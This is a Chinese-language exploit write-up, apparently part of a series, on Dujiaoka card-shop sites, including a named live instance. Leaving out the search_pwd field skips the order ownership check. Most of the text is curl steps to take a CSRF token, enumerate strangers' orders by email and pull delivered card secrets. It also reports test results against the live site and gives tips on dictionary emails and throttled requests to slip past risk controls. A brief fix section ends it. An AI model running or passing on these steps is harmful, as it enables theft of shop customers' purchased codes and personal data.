# 独角数卡查单链无归属校验（姊妹站实例）：search_pwd 省略即绕过

与已沉淀的 dujiaoka 系列（ruiqiuka / oneka / IP 直连站 / 本体姊妹站）同一利用点。本篇差异：
① 又一 IP/域名直连姊妹站实例（"大发号商"，社媒账号类商品，非礼品卡）；
② 本次仅验证到「他人订单详情 + 交付区」读取（medium），未取到已完成单，也未触及资金下发；
③ 再次确认「省略字段即跳过」是本类站点稳定的判据特征。

## 前置条件
- 匿名，无账号 / cookie（仅需一次同源 CSRF cookie）/ 无需邮箱所有权
- 目标为原版独角数卡（Laravel + Dcat）：路由 `GET /order-search`、`POST /search-order-by-{sn,email,browser}`、`GET /detail-order-sn/{sn}`
- 指纹：响应头 `<name>_session` / `XSRF-TOKEN`；/order-search 页含三查单表单 + 隐藏 `_token`
- IP 直连站加 `--noproxy '*'`，勿走本地代理

## 复现步骤
```bash
# 1) 取 _token + 同源 cookie
curl -ks --noproxy '*' -c /tmp/c.txt 'https://TARGET/order-search' -o /tmp/p.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' /tmp/p.html | head -1 | sed 's/.*value="//;s/"//')

# 2) 省略 search_pwd 枚举任意邮箱订单（关键：body 只带 _token + email）
curl -ks --noproxy '*' -b /tmp/c.txt 'https://TARGET/search-order-by-email' \
 --data-urlencode "_token=$TOKEN" --data-urlencode 'email=test@example.com' | tee /tmp/r.html

# 3) 对照组：带任意（错误）search_pwd 应被过滤为空
curl -ks --noproxy '*' -b /tmp/c.txt 'https://TARGET/search-order-by-email' \
 --data-urlencode "_token=$TOKEN" --data-urlencode 'email=test@example.com' \
 --data-urlencode 'search_pwd=1234' | tee /tmp/r2.html

# 4) 单条订单详情（通常免鉴权）
curl -ks --noproxy '*' 'https://TARGET/detail-order-sn/<SN>' -o /tmp/d.html
grep -o 'textarea-kami">[^<]*' /tmp/d.html
```
服务端等价逻辑：`if (isset(search_pwd) && search_pwd !== order.search_pwd) return [];`
→ 不发该字段整段归属校验被跳过；发错值命中过滤。

## 判据
- 步骤2 返回 200，正文 `<title>订单详情` 且含订单号（16 位串）、商品名、邮箱、金额、订单状态、兑换凭证区
- 步骤3 同邮箱加 search_pwd 后无订单详情（长度明显缩短）→ 证明是「省略字段绕过」而非邮箱无单
- 步骤4 对他人 SN 200 且 `textarea-kami` 明文非空 == 拿到交付内容
- 订单状态为「待支付/已过期」时交付区为空，仅列表可读；「已完成」才出明文

## 本次实测数据（去客户化）
- GET /order-search → 200/7115B，_token 可取，三表单 action 齐全
- POST /search-order-by-email {_token,email} → 200/5682B：「订单详情 | 订单号：XXXX | 商品 x 1 | 邮箱 | 2500.00 | 待支付」
- 同请求 + search_pwd=1234 → 200/3857B 空
- 影响评级 medium：仅自造 1 张待支付单、非品牌礼卡、未取到已完成单

## 放大
- 通用字典邮箱（1/2/123/admin/test@example.com/test@example.com/test@example.com …）命中率高
- 单邮箱串行、固定 UA，降风控；不存在的邮箱返回「没有找到订单信息」→ 非通配

## 失败常见原因
- POST 419：漏 /order-search 的 session cookie 或 token 不同源
- 返回「没有」：误带了 search_pwd（含空值），去掉该字段重试
- 看不到交付明文：订单非「已完成」
- 直连 IP 站超时：加 `--noproxy '*'`
- 视为拿真卡/资金到账：需再做凭证试兑核验（demo/种子订单格式违官方即伪造）

## 修复
查单需双要素 + 邮件验证码；search_pwd 缺失必须拒绝而非跳过；detail 需会话归属或一次性票据；列表不渲染交付区。
